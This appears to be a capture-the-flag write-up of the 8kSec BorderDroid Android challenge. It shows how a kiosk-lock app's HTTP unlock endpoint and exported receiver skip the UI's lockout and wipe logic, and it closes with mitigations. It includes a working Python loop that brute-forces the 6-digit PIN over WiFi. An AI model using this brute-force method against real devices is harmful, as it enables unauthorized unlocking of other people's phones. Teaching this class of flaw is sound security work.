---
title: "BorderDroid — 8kSec (International Border Protection)"
published: 2026-08-04
description: "A full walkthrough of the 8kSec BorderDroid challenge: a kiosk-lock app whose remote unlock path (an HTTP server on :8080 plus an exported receiver) completely bypasses the UI lockout/wipe, leaving the 6-digit PIN brute-forceable over WiFi."
image: "/img/certs/8ksec/borderdroid.jpg"
tags: [android, 8ksec, mobile-hacking-lab, exported-components, http-server, brute-force, logic-flaw, reverse-engineering]
category: "mobile"
draft: false
---

## The challenge

BorderDroid is a kiosk-lock app — *International Border Protection* — meant to lock a device behind a **6-digit PIN** and wipe its data after too many failed attempts. The target package is `com.eightksec.borderdroid`. On the surface it looks sound: a locked screen, a PIN pad, and a scary "data will be wiped" promise. The task is to get past it, and the way in is a classic one — the app has **two** ways to check a PIN, and only one of them enforces the rules.

Tools: **jadx-gui** for the static review, **Python** for the proof-of-concept, and **adb**.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui**. Alongside the PIN-entry UI there are two components that have no business being this reachable:

```xml
<service  android:name="...service.HttpUnlockService" android:exported="false"
          android:foregroundServiceType="specialUse"/>
<receiver android:name="...receiver.RemoteTriggerReceiver" android:exported="true">
  <intent-filter>
    <action android:name="...ACTION_PERFORM_REMOTE_TRIGGER"/>
  </intent-filter>
</receiver>
```

So there is an internal **HTTP server** and an **exported, permission-less receiver**. Already we have two unlock paths that live outside the PIN screen.

## HttpUnlockService — a PIN check over the network

Following `HttpUnlockService` in jadx-gui, it starts an embedded HTTP server on **port 8080** with a single endpoint. It does not validate the PIN itself — it forwards whatever it receives to the receiver:

```text
POST /unlock
Content-Type: application/json

{"pin":"123456"}
```

```java
// HttpUnlockService — forwards the PIN to the receiver
Intent i = new Intent("ACTION_PERFORM_REMOTE_TRIGGER");
i.putExtra("pin", receivedPin);
sendBroadcast(i);
```

## RemoteTriggerReceiver — the check that forgot the rules

The receiver takes the PIN and asks `PinStorage` whether it is correct, then unlocks if it is:

```java
// RemoteTriggerReceiver
String pin = intent.getStringExtra("pin");
boolean valid = new PinStorage().verifyPin(context, pin);
if (valid) {
    // unlock the device
}
```

And here is the whole bug. The lockout counter and the data-wipe logic live in the **UI** (`PinEntryActivity`) — they count failed taps on the PIN pad and trigger the wipe. The receiver path calls `PinStorage.verifyPin()` **directly**, counting nothing. No lockout, no wipe, and no rate limiting. There are two doors into the same lock, and the back door has none of the alarms.

## The vulnerability, stated plainly

- There are **two unlock paths with inconsistent security**: the UI enforces lockout + wipe; the network path (`/unlock` → receiver → `verifyPin`) enforces nothing.
- The HTTP endpoint has **no rate limiting**, so the 6-digit space (1,000,000 combinations) can be exhausted at network speed.
- The receiver is **exported with no permission**, so a local app can drive it too.

## Brute-forcing over WiFi

A short Python loop walks the entire PIN space against the unlock endpoint — no wipe is ever triggered because that logic only exists on the screen we are not using:

```python
import requests

TARGET = "http://TARGET_IP:8080/unlock"
for pin in range(1_000_000):
    p = f"{pin:06d}"
    r = requests.post(TARGET, json={"pin": p}, timeout=3)
    if r.status_code == 200 and ("unlock" in r.text.lower() or r.json().get("success")):
        print("[+] PIN found:", p)
        break
```

With no back-off and no lockout, the full space falls in minutes, and the device unlocks while its "wipe after failed attempts" promise sits untouched on the other door.

## Mitigations

- **Enforce the lockout and wipe inside `PinStorage.verifyPin()`**, not in the UI, so every path — screen, HTTP, broadcast — shares the same counter.
- **Rate-limit (and back off exponentially) on the HTTP endpoint**, and bind the server to loopback or remove it entirely; a lock screen has no reason to accept PINs over the network.
- **Make `RemoteTriggerReceiver` non-exported** or guard it with a `signature`-level permission.
- **Never trust a security counter that lives only in the UI layer** — business rules belong where the decision is actually made.
